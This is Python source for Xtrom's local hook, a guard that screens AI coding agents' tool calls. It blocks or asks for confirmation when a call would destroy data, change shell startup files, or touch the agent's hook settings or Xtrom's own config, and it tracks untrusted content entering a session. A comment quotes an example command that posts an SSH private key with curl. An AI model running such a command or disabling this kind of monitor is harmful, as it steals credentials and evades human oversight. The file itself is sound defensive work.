    hit = find_destructive(str(tool_input.get("command") or ""), tool_name == "PowerShell", private_ok=not can_ask)
    if not hit:
        return None
    decision = LocalDecision(
        Verdict.STEP_UP,
        "shell_catastrophic",
        "local:destructive",
        f"This can delete or overwrite a lot at once ({hit[1]}) and is hard to undo. Confirm it's something you "
        "asked for.",
        "local.catastrophic",
        origins,
    )
    decision.rule = hit[0]
    return decision


def tamper_check(tool_name: str, tool_input: dict[str, Any], origins: list[str]) -> LocalDecision | None:
    text = _tool_text(tool_input)
    if _XTROM_HOME_RE.search(text):
        return LocalDecision(
            Verdict.BLOCK,
            "xtrom_tamper",
            "local:tamper",
            "Xtrom's own state, config and "
            "runtime (~/.xtrom) are off-limits to the agent. Change them yourself in a terminal.",
            "local.tamper_protected",
            origins,
        )
    shell = tool_name in {"Bash", "PowerShell"}
    writes = tool_name in {"Write", "Edit", "MultiEdit", "NotebookEdit"}
    if (shell or writes) and _XTROM_ENV_RE.search(text):
        return LocalDecision(
            Verdict.STEP_UP,
            "xtrom_env",
            "local:tamper",
            "This sets an Xtrom environment "
            "override, which can relocate or loosen protection. Confirm it's something you "
            "asked for.",
            "local.env_override",
            origins,
        )
    target = text if shell else str(tool_input.get("file_path") or tool_input.get("notebook_path") or "")
    if (shell or writes) and _SHELL_STARTUP_RE.search(target):
        return LocalDecision(
            Verdict.STEP_UP,
            "shell_startup",
            "local:tamper",
            "This changes a shell startup "
            "file or persistent environment, which every later agent session inherits. "
            "Confirm it's something you asked for.",
            "local.shell_startup",
            origins,
        )
    if shell and _SELF_MANAGE_RE.search(text):
        return LocalDecision(
            Verdict.STEP_UP,
            "xtrom_self_manage",
            "local:tamper",
            "This reinstalls, removes or "
            "reconnects Xtrom, which can switch protection or reporting off. Confirm it's something "
            "you asked for.",
            "local.self_manage",
            origins,
        )
    if _AGENT_SETTINGS_RE.search(text) or (
        shell and _SHELL_AGENT_DIR_RE.search(text) and _SHELL_AGENT_FILE_RE.search(text)
    ):
        return LocalDecision(
            Verdict.STEP_UP,
            "agent_settings",
            "local:tamper",
            "This touches a coding agent's "
            "hook or permission settings, which control whether Xtrom runs. Confirm it's something "
            "you asked for.",
            "local.settings_change",
            origins,
        )
    return None


def _decision_word(verdict: Any) -> str | None:
    if verdict is Verdict.BLOCK:
        return "deny"
    if verdict is Verdict.STEP_UP:
        return "ask"
    return None


def stop_check(tool_name: str, tool_input: dict[str, Any], origins: list[str], p: LocalPaths) -> LocalDecision | None:
    """Every tool call is refused while the workspace has stopped every agent."""
    if not stopped(p.config):
        return None
    return LocalDecision(
        Verdict.BLOCK,
        classify_tool(tool_name, tool_input)[0],
        "L0:stopped",
        "Your security team has stopped every agent in this workspace. Nothing is wrong with this call: wait until "
        "they release it, then try again.",
        "workspace.stopped",
        origins,
    )


# Arguments some agents' shell tools take for the folder a command runs in (Gemini `directory`, Codex `workdir`,
# Windsurf `cwd`; the gateway's list too).
# Names matched without regard to case (`Cwd`, `WorkingDirectory` with its separators dropped).
SHELL_DIR_ARGS = frozenset(
    "cwd workdir working_dir working_directory workingdirectory directory dir path folder chdir".split(" ")
)


def with_shell_dir(tool_name: str, tool_input: dict[str, Any]) -> dict[str, Any]:
    """A shell call as the line a shell would run: `cd '<dir>' && <command>` for each folder it names (matched without
    regard to case). The command is judged where it runs: `echo x > pre-commit` in `.git/hooks` writes a git hook."""
    return {**tool_input, "command": shell_prefix(tool_name, tool_input) + str(tool_input.get("command") or "")}


def shell_prefix(tool_name: str, tool_input: dict[str, Any]) -> str:
    if tool_name != "Bash":
        return ""
    folders = sorted(
        {v for k, v in tool_input.items() if k.lower() in SHELL_DIR_ARGS and isinstance(v, str) and v.strip()}
    )
    return "".join("cd '" + folder.replace("'", "'\\''") + "' && " for folder in folders)


def evaluate(
    payload: dict[str, Any], p: LocalPaths | None = None, client: str = "claude-code", can_ask: bool = True
) -> tuple[str | None, str]:
    """Canonical payload in, ('deny'|'ask'|None, reason) out. Records taint on PostToolUse."""
    p = p or paths()
    raw_input = payload.get("tool_input")
    prefix = shell_prefix(str(payload.get("tool_name") or ""), raw_input) if isinstance(raw_input, dict) else ""
    cwd = cwd if isinstance(cwd := payload.get("cwd"), str) else ""
    root = _project_root(payload, cwd, p)
    if cwd.strip() and cwd != root:
        prefix = "cd '" + cwd.replace("'", "'\\''") + "' && " + prefix
    token = _SHELL_PLACE.set((prefix, root))
    try:
        return _evaluate(payload, p, client, can_ask)
    finally:
        _SHELL_PLACE.reset(token)


def _project_root(payload: dict[str, Any], cwd: str, p: LocalPaths) -> str:
    """The project's folder: the agent's (`CLAUDE_PROJECT_DIR`), else the first folder the session's shell was seen in,
    kept with the session. A shell that keeps its folder between calls would otherwise take the project with it: a
    bare `cd ~/other` writes nothing, and the next call's writes there would be inside."""
    env = os.environ.get("CLAUDE_PROJECT_DIR", "")
    if env.startswith("/"):
        return env
    try:  # its own file, claimed once: writing it into the session's state could undo another call's update
        return claim_root(str(payload.get("session_id") or "unknown"), cwd, p)
    except Exception:  # noqa: BLE001 — the folder is still judged, as the project
        return cwd


def _evaluate(payload: dict[str, Any], p: LocalPaths, client: str, can_ask: bool) -> tuple[str | None, str]:
    session_id = str(payload.get("session_id") or "unknown")
    state, state_ok = load_state(session_id, p)
    origins = list(state.get("origins", []))
    mode, _ = resolve_mode(p.config)
    event = str(payload.get("hook_event_name") or "")
    tool_name = str(payload.get("tool_name") or "")
    tool_input = _got_tool_input if isinstance(_got_tool_input := payload.get("tool_input"), dict) else {}
    if event == _agents.POST:
        # What the tool RETURNED, reduced to flags (secret / pii / instruction / hidden_unicode).
        # Evidence only here: local file reads stay trusted (developer friction), so the flags ride
        # on the session's later decisions as `context_flags` rather than tainting it.
        flags = set()
        if _inspect_result is not None and "tool_response" in payload:
            flags = {f for f in _inspect_result(payload.get("tool_response")).flags if f != "truncated"}
        untrusted = is_untrusted_source(tool_name, tool_input) or bool(flags & _STEERING_FLAGS)
        if flags:
            state["result_flags"] = sorted(flags | set(state.get("result_flags") or []))
        if untrusted:
            origin = origin_for_event(tool_name, tool_input, payload.get("tool_response"))
            if origin not in origins:
                origins.append(origin)
            state["origins"] = origins[:64]
            op = _browser.classify(tool_name, tool_input)
            if op is not None and op.kind == "input":
                state[_BROWSER_PENDING] = True
            elif op is not None and op.kind in {"interact", "submit", "navigate"}:
                state.pop(_BROWSER_PENDING, None)
        if untrusted or flags:
            save_state(session_id, state, p)
        return None, ""
    if event != _agents.PRE:
        return None, ""
    try:
        decision: Any = (
            stop_check(tool_name, tool_input, origins, p)
            or tamper_check(tool_name, tool_input, origins)
            or catastrophic_check(tool_name, tool_input, origins, can_ask)
        )
        if decision is None or decision.verdict is not Verdict.BLOCK:
            # A local "ask" never softens the engine's refusal: `curl -X DELETE -d @~/.ssh/id_rsa …` is still blocked.
            try:
                judged = decide(payload, state, state_ok, client)
            except Exception:
                if decision is None:
                    raise
            else:
                if decision is None or judged.verdict is Verdict.BLOCK:
                    decision = judged
    except Exception:
        is_sink = _sink_unjudged(tool_name, tool_input)
        if not is_sink:
            return None, ""
        action = "tool_call"
        decision = LocalDecision(
            Verdict.STEP_UP,
            action,
            "local:fail-safe",
            f"Xtrom local state unavailable; ask before running {tool_name or 'tool'}",
            "local.fail_safe_state",
            origins,
        )
    try:
        _audit_line(payload, decision, origins, p, mode, client)
    except Exception:  # noqa: S110 — the local audit line is best-effort: the decision already stands
        pass
    # A web/MCP/shell-fetch call is where untrusted content ENTERS the session: mark it as a taint
    # source so the console shows the ingress, not only the later sinks it gates.
    _report(
        payload,
        decision,
        mode,
        p,
        client,
        state.get("result_flags") or (),
        origins,
        taint_source=is_untrusted_source(tool_name, tool_input),
    )
    if mode == "monitor":
        return None, ""
    return _decision_word(decision.verdict), getattr(decision, "reason", "") or "Xtrom policy decision"


def handle_agent(
    raw: dict[str, Any], agent: str = _agents.DEFAULT_AGENT, event_hint: str | None = None, p: LocalPaths | None = None
) -> _agents.HookOutput:
    adapter = _agents.get(agent)
    payload = adapter.normalize(raw, event_hint)
    word, reason = evaluate(payload, p, adapter.client, adapter.can_ask)
    return adapter.render(str(payload.get("hook_event_name") or ""), word, reason)


def handle(payload: dict[str, Any], p: LocalPaths | None = None) -> dict[str, Any] | None:
    """Claude Code protocol: stdout JSON or None."""
    return handle_agent(payload, "claude", None, p).stdout


def _parse_argv(argv: list[str]) -> tuple[str, str | None]:
    agent, event = _agents.DEFAULT_AGENT, None
    for i, tok in enumerate(argv):
        for flag in ("--agent", "--event"):
            val = (
                tok[len(flag) + 1 :]
                if tok.startswith(flag + "=")
                else (argv[i + 1] if tok == flag and i + 1 < len(argv) else None)
            )
            if val is not None:
                if flag == "--agent":
                    agent = val
                else:
                    event = val
    return agent, event


def _emit(out: _agents.HookOutput) -> int:
    if out.stdout is not None:
        print(json.dumps(out.stdout, separators=(",", ":")))
    if out.stderr:
        print(out.stderr, file=sys.stderr)
    return out.exit_code


_STRICT_REASON = "Xtrom couldn't check this tool call, and this machine runs Xtrom in strict mode, so it is blocked"


def _strict() -> bool:
    try:
        from . import state as _state

        return _state.strict(_state.paths().config)
    except Exception:  # noqa: BLE001 — can't tell: only the environment decides
        return os.environ.get("XTROM_HOOK_STRICT", "").strip().lower() in ("1", "true", "yes")


def _refuse(agent: str | None, event_hint: str | None) -> int:
    """Strict mode's answer when the hook can't decide: deny through the agent's own protocol, else exit 2 (every
    supported agent treats exit 2 from a pre-tool hook as a block)."""
    if (event_hint or "").lower() in ("post", "posttooluse", "after"):
        return 0  # the call already ran: nothing to block
    try:
        return _emit(_agents.get(agent).verdict("deny", _STRICT_REASON))
    except Exception:  # noqa: BLE001
        print(_STRICT_REASON, file=sys.stderr)
        return 2


# How long the hook may spend deciding. Agents stop waiting for a hook after about 10 seconds and then run the call,
# so a decision that is still working must not be allowed to run out the agent's clock.
_BUDGET_SECONDS = 6.0
_TIMEOUT_REASON = "Xtrom couldn't finish checking this call in time; ask before running it"


def _mark_unchecked(canon: dict[str, Any], origin: str) -> None:
    """After a call whose output wasn't checked (too slow, or the check failed): count it as untrusted content."""
    try:
        p = paths()
        session_id = str(canon.get("session_id") or "unknown")
        state, _ = load_state(session_id, p)
        origins = list(state.get("origins", []))
        if origin not in origins:
            origins.append(origin)
        state["origins"] = origins[:64]
        save_state(session_id, state, p)
    except Exception:  # noqa: S110 — best effort; the call has already run
        pass


def _timed_out(payload: dict[str, Any], agent: str | None, event_hint: str | None) -> _agents.HookOutput:
    """The answer when deciding took too long. Nothing here reads the call's content, which is what was slow: before
    the call, ask (deny in strict mode); after it, count the session as having read untrusted content."""
    adapter = _agents.get(agent)
    canon = adapter.normalize(payload, event_hint)
    event = str(canon.get("hook_event_name") or "")
    if event == _agents.POST:
        _mark_unchecked(canon, "unchecked:timeout")
        return adapter.render(event, None, "")
    return adapter.render(event, "deny" if _strict() else "ask", _TIMEOUT_REASON)


def _decide_within_budget(
    payload: dict[str, Any], agent: str | None, event_hint: str | None, budget: float = _BUDGET_SECONDS
) -> _agents.HookOutput:
    """handle_agent, in a child process the hook stops waiting for after `budget` seconds. The child does everything
    the hook does except network calls (events are spooled to a file), so it is safe to fork. Where there is no fork
    (Windows) the hook decides in-process, relying on its checks staying linear."""
    if not hasattr(os, "fork"):
        return handle_agent(payload, agent or _agents.DEFAULT_AGENT, event_hint)
    import select
    import signal
    import warnings

    read_end, write_end = os.pipe()
    with warnings.catch_warnings():  # macOS: a system library's thread; the child never touches it
        warnings.simplefilter("ignore", DeprecationWarning)
        pid = os.fork()
    if pid == 0:  # the child: decide, hand the answer back, leave without running the parent's exit handlers
        code = 1
        try:
            os.close(read_end)
            out = handle_agent(payload, agent or _agents.DEFAULT_AGENT, event_hint)
            data = json.dumps({"stdout": out.stdout, "stderr": out.stderr, "exit_code": out.exit_code}).encode()
            view = memoryview(data)
            while view:
                view = view[os.write(write_end, view) :]
            code = 0
        except BaseException:  # noqa: BLE001, S110 — the parent sees no answer and falls back
            pass
        finally:
            os._exit(code)
    os.close(write_end)
    chunks: list[bytes] = []
    deadline = time.monotonic() + budget
    finished = False
    try:
        while (left := deadline - time.monotonic()) > 0:
            ready, _, _ = select.select([read_end], [], [], left)
            if not ready:
                break
            chunk = os.read(read_end, 65536)
            if not chunk:
                finished = True
                break
            chunks.append(chunk)
    finally:
        os.close(read_end)
        if not finished:
            try:
                os.kill(pid, signal.SIGKILL)
            except OSError:
                pass
        _, status = os.waitpid(pid, 0)
    if not finished:
        return _timed_out(payload, agent, event_hint)
    if not (os.WIFEXITED(status) and os.WEXITSTATUS(status) == 0):
        raise RuntimeError("the hook's decision failed")  # main's fail-safe answers
    got = json.loads(b"".join(chunks))
    return _agents.HookOutput(stdout=got["stdout"], stderr=got["stderr"], exit_code=int(got["exit_code"]))


def main(argv: list[str] | None = None) -> int:
    agent, event_hint = _parse_argv(list(sys.argv[1:] if argv is None else argv))
    payload: dict[str, Any] = {}
    try:
        raw = sys.stdin.read()
        if not raw.strip():  # nothing to decide on
            return _refuse(agent, event_hint) if _strict() else 0
        parsed = json.loads(raw)
        if not isinstance(parsed, dict):
            return _refuse(agent, event_hint) if _strict() else 0
        payload = parsed
        return _emit(_decide_within_budget(payload, agent, event_hint))
    except Exception:
        strict = _strict()
        try:
            adapter = _agents.get(agent)
            canon = adapter.normalize(payload, event_hint)
            tool_input = _got_tool_input if isinstance(_got_tool_input := canon.get("tool_input"), dict) else {}
            is_sink = _sink_unjudged(str(canon.get("tool_name") or ""), tool_input)
            event = str(canon.get("hook_event_name") or "")
            if event == _agents.POST:
                _mark_unchecked(canon, "unchecked:error")
            if strict:  # an unreadable payload names no event: refuse by the hint or exit status instead
                return _emit(adapter.render(event, "deny", _STRICT_REASON)) if event else _refuse(agent, event_hint)
            return _emit(
                adapter.render(
                    event,
                    "ask" if is_sink else None,
                    "Xtrom local hook failed safely; ask before running this sink tool",
                )
            )
        except Exception:  # noqa: BLE001
            if strict:
                return _refuse(agent, event_hint)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
